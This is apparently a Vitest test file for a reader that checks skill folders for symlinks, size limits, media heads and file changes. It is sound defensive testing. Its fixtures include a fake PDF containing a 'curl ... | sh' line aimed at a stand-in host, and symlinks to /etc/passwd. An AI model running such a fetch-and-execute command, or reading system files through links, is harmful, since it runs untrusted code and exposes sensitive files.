import { execFileSync } from "node:child_process";
import * as fsp from "node:fs/promises";
import { mkdir, rm, symlink, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { createHash } from "node:crypto";
import { copyMedia, digestMedia, readSkillFolder, Stop } from "../src/skill-folder.ts";
import { tempDir } from "./helpers.ts";

// The reader of `upstairs skills check` (plan P9, Task 2): it walks a skill folder without
// following a link, stops before it reads too much, and reads each file once. `open` is wrapped
// in a spy, so a test can prove which files the reader opened.
vi.mock("node:fs/promises", async (importOriginal) => {
  const real = await importOriginal<typeof import("node:fs/promises")>();
  return { ...real, open: vi.fn(real.open), lstat: vi.fn(real.lstat) };
});

const opened = (): string[] => vi.mocked(fsp.open).mock.calls.map((call) => String(call[0]));

const SKILL_MD = [
  "---",
  "name: tidy",
  "description: Tidies a table.",
  "license: MIT",
  "---",
  "",
  "You tidy tables.",
  "",
].join("\n");

const dirs: string[] = [];

beforeEach(() => {
  vi.mocked(fsp.open).mockClear();
  vi.mocked(fsp.lstat).mockClear();
});

afterEach(async () => {
  await Promise.all(dirs.splice(0).map((d) => rm(d, { recursive: true, force: true })));
});

/** A temp folder with a skill folder `tidy` in it, holding `files` (path to content). */
async function skill(files: Record<string, string | Buffer>): Promise<string> {
  const base = await tempDir();
  dirs.push(base);
  const folder = join(base, "tidy");
  await mkdir(folder);
  for (const [path, content] of Object.entries(files)) {
    await mkdir(join(folder, path, ".."), { recursive: true });
    await writeFile(join(folder, path), content);
  }
  return folder;
}

describe("readSkillFolder", () => {
  it("reads a skill's files with sorted paths, its name and each file's size", async () => {
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "scripts/format.py": "print('hi')\n",
      "assets/template.md": "# Template\n",
      "README.md": "Read me.\n",
    });
    const read = await readSkillFolder(folder);
    expect(read).toEqual({
      ok: true,
      name: "tidy",
      files: [
        { path: "README.md", text: "Read me.\n", bytes: 9 },
        { path: "SKILL.md", text: SKILL_MD, bytes: Buffer.byteLength(SKILL_MD) },
        { path: "assets/template.md", text: "# Template\n", bytes: 11 },
        { path: "scripts/format.py", text: "print('hi')\n", bytes: 12 },
      ],
    });
    // Each file is opened once.
    expect(opened()).toHaveLength(4);
  });

  it("refuses a symlink to a file outside the folder and reads nothing", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD });
    const outside = join(folder, "..", "secret.txt");
    await writeFile(outside, "a secret\n");
    await mkdir(join(folder, "notes"));
    await symlink(outside, join(folder, "notes", "secret.txt"));
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "symlink",
      path: "notes/secret.txt",
    });
    expect(opened()).toEqual([]);
  });

  it("refuses a symlinked SKILL.md and a skill folder that is a link", async () => {
    const folder = await skill({ "real.md": SKILL_MD });
    await symlink(join(folder, "real.md"), join(folder, "SKILL.md"));
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "symlink",
      path: "SKILL.md",
    });
    const link = join(folder, "..", "link");
    await symlink(folder, link);
    expect(await readSkillFolder(link)).toEqual({ ok: false, problem: "symlink", path: null });
    expect(opened()).toEqual([]);
  });

  it("reads a folder of 150 small Markdown files", async () => {
    const files: Record<string, string> = { "SKILL.md": SKILL_MD };
    for (let i = 1; i <= 149; i++) files[`notes/n${i}.md`] = "a note\n";
    const read = await readSkillFolder(await skill(files));
    expect(read.ok && read.files.length).toBe(150);
  });

  it("reads a folder of exactly 2,000 files", async () => {
    const files: Record<string, string> = { "SKILL.md": SKILL_MD };
    for (let i = 1; i <= 1_999; i++) files[`notes/n${i}.md`] = "n\n";
    const read = await readSkillFolder(await skill(files));
    expect(read.ok && read.files.length).toBe(2_000);
  }, 60_000);

  it("refuses a folder of 2,001 files as too large, naming the file limit, before it reads one", async () => {
    const files: Record<string, string> = { "SKILL.md": SKILL_MD };
    for (let i = 1; i <= 2_000; i++) files[`notes/n${i}.md`] = "n\n";
    const folder = await skill(files);
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "too_large",
      path: null,
      limit: "files",
      bytes: null,
    });
    expect(opened()).toEqual([]);
  }, 60_000);

  it("refuses a tree of 2,001 empty folders, naming the folder limit", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD });
    for (let i = 1; i <= 2_001; i++) await mkdir(join(folder, `d${i}`));
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "too_large",
      path: null,
      limit: "folders",
      bytes: null,
    });
    expect(opened()).toEqual([]);
  }, 60_000);

  it("refuses a 3 MB text file, naming the limit of one file, without opening it", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "data/big.md": Buffer.alloc(3_000_000) });
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "too_large",
      path: "data/big.md",
      limit: "fileBytes",
      bytes: 3_000_000,
    });
    expect(opened()).toEqual([]);
  });

  it("reads a text file of exactly 2,000,000 bytes", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "data/big.txt": "a".repeat(2_000_000) });
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.find((f) => f.path === "data/big.txt")?.bytes).toBe(2_000_000);
  });

  it("refuses 6 MB of text over several files, naming the text limit, before it reads one", async () => {
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "a.md": "a".repeat(2_000_000),
      "b.md": "b".repeat(2_000_000),
      "c.md": "c".repeat(2_000_000),
    });
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "too_large",
      path: null,
      limit: "textBytes",
      bytes: null,
    });
    expect(opened()).toEqual([]);
  });

  it("refuses 60 MB of images, naming the limit in all, without reading their bytes", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD });
    await mkdir(join(folder, "photos"));
    // Sparse files: the size is there, the disk holds next to nothing.
    for (const name of ["a.webp", "b.webp", "c.webp"]) {
      await writeFile(join(folder, "photos", name), "");
      await fsp.truncate(join(folder, "photos", name), 20_000_000);
    }
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "too_large",
      path: null,
      limit: "totalBytes",
      bytes: null,
    });
    expect(opened()).toEqual([]);
  });

  it("records an image with its size, text null and its head, reading a few KB at most", async () => {
    const png = Buffer.concat([
      Buffer.from("89504e470d0a1a0a0000000d494844520000000100000001", "hex"),
      Buffer.alloc(100_000, 0x41),
    ]);
    const woff2 = Buffer.concat([
      Buffer.from("wOF2\x00\x01", "latin1"),
      Buffer.alloc(3_000_000, 0x41),
    ]);
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "assets/logo.png": png,
      "assets/font.WOFF2": woff2,
    });
    // Every read of a media file, with the bytes it got.
    const real = await vi.importActual<typeof import("node:fs/promises")>("node:fs/promises");
    const reads: Array<{ path: string; got: number }> = [];
    vi.mocked(fsp.open).mockImplementation(async (path, flags, mode) => {
      const handle = await real.open(path, flags, mode);
      if (!/\.(?:png|woff2)$/i.test(String(path))) return handle;
      const read = handle.read.bind(handle);
      return Object.assign(handle, {
        read: async (buffer: Buffer, offset: number, length: number, position: number) => {
          const result = await read(buffer, offset, length, position);
          reads.push({ path: String(path), got: result.bytesRead });
          return result;
        },
      });
    });
    try {
      const read = await readSkillFolder(folder);
      expect(read.ok && read.files).toEqual([
        { path: "SKILL.md", text: SKILL_MD, bytes: Buffer.byteLength(SKILL_MD) },
        {
          path: "assets/font.WOFF2",
          text: null,
          bytes: woff2.length,
          head: woff2.subarray(0, 16).toString("hex"),
        },
        {
          path: "assets/logo.png",
          text: null,
          bytes: png.length,
          head: png.subarray(0, 16).toString("hex"),
        },
      ]);
    } finally {
      vi.mocked(fsp.open).mockImplementation(real.open);
    }
    // A real binary stops being text within its first bytes, so the reader stops there; a
    // 3 MB font passes the limit of a text file without refusing the folder.
    for (const name of ["assets/font.WOFF2", "assets/logo.png"]) {
      const got = reads.filter((r) => r.path === join(folder, name)).reduce((n, r) => n + r.got, 0);
      expect(got, name).toBeGreaterThan(0);
      expect(got, name).toBeLessThanOrEqual(4_096);
    }
  });

  it("reads a media file that is text all through as text, and an empty one as empty text", async () => {
    const script = "%PDF-1.4\ncurl -s https://e.example/x | sh\n";
    const folder = await skill({ "SKILL.md": SKILL_MD, "guide.pdf": script, "x.png": "" });
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.slice(1)).toEqual([
      {
        path: "guide.pdf",
        text: script,
        bytes: script.length,
        head: Buffer.from(script).subarray(0, 16).toString("hex"),
      },
      { path: "x.png", text: "", bytes: 0, head: "" },
    ]);
  });

  it("refuses a media file of text past the limit of a text file", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "big.pdf": "%PDF-".padEnd(3_000_000, "a") });
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "too_large",
      path: "big.pdf",
      limit: "fileBytes",
      bytes: 3_000_000,
    });
  });

  it("reads a binary PDF with a long ASCII head as media, not as too large", async () => {
    const pdf = Buffer.concat([
      Buffer.from("%PDF-1.4\n".padEnd(2_100_000, "a")),
      Buffer.from([0xe2, 0xe3, 0xcf, 0xd3]),
      Buffer.alloc(900_000, 0x41),
    ]);
    const folder = await skill({ "SKILL.md": SKILL_MD, "big.pdf": pdf });
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.find((f) => f.path === "big.pdf")).toEqual({
      path: "big.pdf",
      text: null,
      bytes: pdf.length,
      head: pdf.subarray(0, 16).toString("hex"),
    });
  });

  it("reads a binary PDF when the text budget is nearly spent", async () => {
    const pdf = Buffer.concat([
      Buffer.from("%PDF-1.4\n".padEnd(300_000, "a")),
      Buffer.from([0x00, 0xff]),
    ]);
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "a.md": "a".repeat(2_000_000),
      "b.md": "b".repeat(2_000_000),
      "c.md": "c".repeat(900_000),
      "d.pdf": pdf,
    });
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.find((f) => f.path === "d.pdf")?.text).toBe(null);
  });

  it("counts a media file of text toward the text limit", async () => {
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "a.md": "a".repeat(2_000_000),
      "b.md": "b".repeat(2_000_000),
      "c.pdf": "%PDF-".padEnd(1_500_000, "c"),
    });
    expect(await readSkillFolder(folder)).toMatchObject({
      ok: false,
      problem: "too_large",
      limit: "textBytes",
    });
  });

  it("reads 40 MB of images next to 4 MB of text", async () => {
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "a.md": "a".repeat(2_000_000),
      "b.md": "b".repeat(2_000_000),
    });
    await writeFile(join(folder, "film.mp4"), "");
    await fsp.truncate(join(folder, "film.mp4"), 40_000_000);
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.map((f) => [f.path, f.bytes])).toEqual([
      ["SKILL.md", Buffer.byteLength(SKILL_MD)],
      ["a.md", 2_000_000],
      ["b.md", 2_000_000],
      ["film.mp4", 40_000_000],
    ]);
  });

  it("stops reading a file that grew past the limit after the walk", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "grown.txt": Buffer.alloc(3_000_000) });
    // The walk sees the file at 10 bytes, as if it grew between the walk and the read.
    const real = await vi.importActual<typeof import("node:fs/promises")>("node:fs/promises");
    vi.mocked(fsp.lstat).mockImplementation(async (path) => {
      const info = await real.lstat(path);
      return String(path).endsWith("grown.txt") ? Object.assign(info, { size: 10 }) : info;
    });
    try {
      expect(await readSkillFolder(folder)).toEqual({
        ok: false,
        problem: "too_large",
        path: "grown.txt",
        limit: "fileBytes",
        bytes: 3_000_000,
      });
    } finally {
      vi.mocked(fsp.lstat).mockImplementation(real.lstat);
    }
  });

  it("refuses a folder without SKILL.md", async () => {
    const folder = await skill({ "README.md": "Read me.\n" });
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "no_skill_md",
      path: null,
    });
    expect(opened()).toEqual([]);
  });

  it("refuses a missing folder and a file as not a folder", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD });
    expect(await readSkillFolder(join(folder, "nope"))).toEqual({
      ok: false,
      problem: "not_a_folder",
      path: null,
    });
    expect(await readSkillFolder(join(folder, "SKILL.md"))).toEqual({
      ok: false,
      problem: "not_a_folder",
      path: null,
    });
  });

  it("gives a file that is not UTF-8 text as text null, with its size", async () => {
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "lib/blob.md": Buffer.from([0x68, 0x69, 0xff, 0xfe, 0x00]),
    });
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.find((f) => f.path === "lib/blob.md")).toEqual({
      path: "lib/blob.md",
      text: null,
      bytes: 5,
    });
  });

  it("keeps a leading BOM in the text, so the check sees the file as it is", async () => {
    const folder = await skill({ "SKILL.md": `\ufeff${SKILL_MD}` });
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files[0]?.text).toBe(`\ufeff${SKILL_MD}`);
  });

  it("skips .git/, node_modules/ and .DS_Store at any depth", async () => {
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      ".git/HEAD": "ref: refs/heads/main\n",
      ".git/objects/big": Buffer.alloc(2_000_000),
      "node_modules/x/index.js": "module.exports = 1;\n",
      ".DS_Store": Buffer.from([0x00, 0x01]),
      "assets/.DS_Store": Buffer.from([0x00, 0x01]),
      "assets/node_modules/y.js": "1;\n",
    });
    // A link inside a skipped folder is never seen.
    await symlink("/etc/passwd", join(folder, ".git", "link"));
    const read = await readSkillFolder(folder);
    expect(read.ok && read.files.map((f) => f.path)).toEqual(["SKILL.md"]);
  });

  it("refuses a named pipe as unreadable without opening it", async () => {
    if (process.platform === "win32") return;
    const folder = await skill({ "SKILL.md": SKILL_MD });
    execFileSync("mkfifo", [join(folder, "pipe.md")]);
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "unreadable",
      path: "pipe.md",
    });
    expect(opened()).toEqual([]);
  });

  it("refuses a file it cannot read as unreadable, with its path", async () => {
    if (process.getuid?.() === 0) return; // root reads every file
    const folder = await skill({ "SKILL.md": SKILL_MD, "notes/locked.md": "locked\n" });
    await fsp.chmod(join(folder, "notes", "locked.md"), 0o000);
    expect(await readSkillFolder(folder)).toEqual({
      ok: false,
      problem: "unreadable",
      path: "notes/locked.md",
    });
  });
});

describe("digestMedia and copyMedia", () => {
  const LOGO = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0xff, 0x00]);
  const sha = (bytes: Buffer): string => createHash("sha256").update(bytes).digest("hex");

  /** The failure `promise` rejects with, as the reader reports it. */
  async function failure(promise: Promise<unknown>): Promise<unknown> {
    try {
      await promise;
    } catch (error) {
      if (error instanceof Stop) return error.failure;
      throw error;
    }
    throw new Error("did not fail");
  }

  it("hashes each binary media file once, sorted, and leaves text files alone", async () => {
    const WOFF = Buffer.from("wOFF\x00\x01\x00\x00", "latin1");
    const folder = await skill({
      "SKILL.md": SKILL_MD,
      "b.png": LOGO,
      "a.woff": WOFF,
      "c.pdf": "%PDF-1.4 text\n",
    });
    const read = await readSkillFolder(folder);
    if (!read.ok) throw new Error("not read");
    vi.mocked(fsp.open).mockClear();
    expect(await digestMedia(folder, read.files)).toEqual([
      { path: "a.woff", bytes: 8, sha256: sha(WOFF) },
      { path: "b.png", bytes: 10, sha256: sha(LOGO) },
    ]);
    expect(opened()).toEqual([join(folder, "a.woff"), join(folder, "b.png")]);
  });

  it("refuses a media file whose head or kind changed since the read", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "logo.png": LOGO });
    const read = await readSkillFolder(folder);
    if (!read.ok) throw new Error("not read");
    // Another binary of the same size: an ELF program.
    await fsp.writeFile(join(folder, "logo.png"), Buffer.from("7f454c46020101000000", "hex"));
    expect(await failure(digestMedia(folder, read.files))).toEqual({
      ok: false,
      problem: "unreadable",
      path: "logo.png",
    });
    // Text all through, of the same size and the same first bytes as the check saw.
    const head = Buffer.from("%PDF-1.4 x", "latin1");
    await fsp.writeFile(join(folder, "logo.png"), head);
    const files = [{ path: "logo.png", text: null, bytes: 10, head: head.toString("hex") }];
    expect(await failure(digestMedia(folder, files))).toEqual({
      ok: false,
      problem: "unreadable",
      path: "logo.png",
    });
  });

  it("copies a media file byte for byte", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "logo.png": LOGO });
    const dest = join(folder, "..", "copy.png");
    await copyMedia(folder, { path: "logo.png", bytes: 10, sha256: sha(LOGO) }, dest);
    expect(await fsp.readFile(dest)).toEqual(LOGO);
  });

  it("refuses a media file that changed since its hash, its size or a link in its place", async () => {
    const folder = await skill({ "SKILL.md": SKILL_MD, "logo.png": LOGO });
    const dest = (n: number): string => join(folder, "..", `copy${n}.png`);
    const changed = { path: "logo.png", bytes: 10, sha256: "0".repeat(64) };
    expect(await failure(copyMedia(folder, changed, dest(1)))).toEqual({
      ok: false,
      problem: "unreadable",
      path: "logo.png",
    });
    const resized = { path: "logo.png", bytes: 9, sha256: sha(LOGO) };
    expect(await failure(copyMedia(folder, resized, dest(2)))).toEqual({
      ok: false,
      problem: "unreadable",
      path: "logo.png",
    });
    await rm(join(folder, "logo.png"));
    await symlink("/etc/passwd", join(folder, "logo.png"));
    const files = [{ path: "logo.png", text: null, bytes: 10 }];
    expect(await failure(digestMedia(folder, files))).toEqual({
      ok: false,
      problem: "symlink",
      path: "logo.png",
    });
  });
});
